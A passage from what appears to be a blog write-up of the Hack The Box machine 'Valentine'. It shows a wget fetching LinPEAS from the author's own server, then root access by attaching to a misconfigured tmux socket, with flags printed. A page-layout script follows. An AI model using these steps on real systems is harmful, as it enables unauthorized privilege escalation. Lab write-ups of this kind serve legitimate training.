hype@Valentine:~$ ls
Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos  user.txt
hype@Valentine:~$ cat user.txt 
da3868b1a1166507740840******
```

### Privilege Escalation

At first i setup a python http.server and upload a linpeas
```terminal
hype@Valentine:~$ wget http://10.10.16.78:8000/linpeas.sh
--2026-12-02 11:06:37--  http://10.10.16.78:8000/linpeas.sh
Connecting to 10.10.16.78:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1833141 (1.7M) [text/x-sh]
Saving to: `linpeas.sh'

100%[====================================================================================================================================================>] 1,833,141   1.04M/s   in 1.7s    

2026-12-02 11:06:39 (1.04 MB/s) - `linpeas.sh' saved [1833141/1833141]
```
Also i add +x permision to be executable.
After couple of minutes ended it up, with that.
```bash
root       1050  0.0  0.1  26416  1672 ?        Ss   11:00   0:00 /usr/bin/tmux -S /.devs/dev_sess
```
We can just wrote it in terminal and we will be a root.
```terminal
root@Valentine:/home/hype# id
uid=0(root) gid=0(root) groups=0(root)
root@Valentine:/home/hype# cat /root/root.txt
d824873cef63734f6a23f960be91fc66
```
Server tmux was a process that was running in the background, which managed all sessions, windows, etc.
Socket Unix special file through which clients (command tmux attach) communicate with a server.
What was possible, because the socket file /.devs/dev_sess had overly permissive privileges, is a classic example of misconfiguration.

### Sumary
The box wasn't that easy; I found a key in a /dev directory, the developer store that is in hexdecimal, and then got caught in a rabbit hole by interpreting wrong the notes in the /dev directory, but after a couple of minutes of waste, i've made a dipper enumeration and found the exac vulnreability,
that move me forward. It was a heartfelt vulnerability from 2014. I found there a password under base64, then moved to SSH, and after running a LinPEAS, a Tmux caught my eye, and I obtained a root.


<script>
document.addEventListener("DOMContentLoaded", function() {
  const content = document.querySelector('.markdown-body');
  if (!content) return;

  // Automatyczne dane z Front Matter na górze strony
  const boxName = "{{ page.box }}";
  const boxIp = "{{ page.box_ip }}";
  const boxOs = "{{ page.box_os }}";
  const boxDiff = "{{ page.box_difficulty }}";

  if (!boxName) return;

  // 1. Tworzymy kontener dwukolumnowy (Sidebar + Tekst)
  const wrapper = document.createElement('div');
  wrapper.className = 'blog-layout-wrapper';

  // 2. Tworzymy boczny panel (Sidebar)
  const aside = document.createElement('aside');
  aside.className = 'dynamic-sidebar';
  aside.innerHTML = `<h3 class="sidebar-box-title">HTB: ${boxName}</h3>`;
  
  const ul = document.createElement('ul');
  ul.className = 'sidebar-menu';

  // AUTOMATYKA: Łapiemy wszystkie prawdziwe podrozdziały (h2) z Twojego tekstu
  const headings = content.querySelectorAll('h2');
  
  if (headings.length > 0) {
    headings.forEach((heading, index) => {
      // Generujemy bezpieczne ID dla linku, jeśli nagłówek go nie ma
      if (!heading.id) {
        heading.id = 'section-' + index;
      }
      
      const li = document.createElement('li');
      // Pierwszy element dostaje klasę 'active' na start
      li.className = 'sidebar-item' + (index === 0 ? ' active' : '');
      li.innerHTML = `<a href="#${heading.id}">${heading.innerText}</a>`;
      ul.appendChild(li);
    });
  } else {
    // Rezerwowy punkt, gdyby w poście nie było jeszcze żadnych nagłówków h2
    const li = document.createElement('li');
    li.className = 'sidebar-item active';
    li.innerHTML = `<a href="#">overview</a>`;
    ul.appendChild(li);
  }
  aside.appendChild(ul);

  // 3. Kontener na właściwy tekst artykułu
  const articleContainer = document.createElement('div');
  articleContainer.className = 'main-article-content';

  // Przebudowa struktury kodu na stronie
  content.parentNode.insertBefore(wrapper, content);
  wrapper.appendChild(aside);
  wrapper.appendChild(articleContainer);
  articleContainer.appendChild(content);

  // 4. Generowanie paska parametrów pod głównym tytułem (h1)
  const mainTitle = articleContainer.querySelector('h1');
  if (boxIp || boxOs || boxDiff) {
    const metaBar = document.createElement('div');
    metaBar.className = 'post-htb-metadata-bar';

    const osIcon = boxOs && boxOs.toLowerCase() === 'linux' ? '🐧' : '🪟';
    
    metaBar.innerHTML = `
      <div class="meta-bar-item">
        <span class="meta-bar-label">TARGET IP:</span>
        <span class="meta-bar-value target-ip">${boxIp ? boxIp : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">OS:</span>
        <span class="meta-bar-value">${osIcon} ${boxOs ? boxOs : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">DIFFICULTY:</span>
        <span class="meta-bar-value diff-text ${boxDiff ? boxDiff.toLowerCase() : ''}">${boxDiff ? boxDiff : 'N/A'}</span>
      </div>
    `;

    // Wstrzykujemy pasek idealnie pod główny nagłówek h1 (np. Anogota9)
    if (mainTitle) {
      mainTitle.parentNode.insertBefore(metaBar, mainTitle.nextSibling);
    } else {
      content.insertBefore(metaBar, content.firstChild);
    }
  }

  // Automatyczne przełączanie podświetlenia menu podczas przewijania strony (Scroll Spy)
  window.addEventListener('scroll', () => {
    let current = '';
    headings.forEach(heading => {
      const headingTop = heading.getBoundingClientRect().top;
      if (headingTop < 100) {
        current = heading.id;
      }
    });

    if (current) {
      document.querySelectorAll('.sidebar-item').forEach(li => {
        li.classList.remove('active');
        const a = li.querySelector('a');
        if (a && a.getAttribute('href') === `#${current}`) {
          li.classList.add('active');
        }
      });
    }
  });
});
</script>
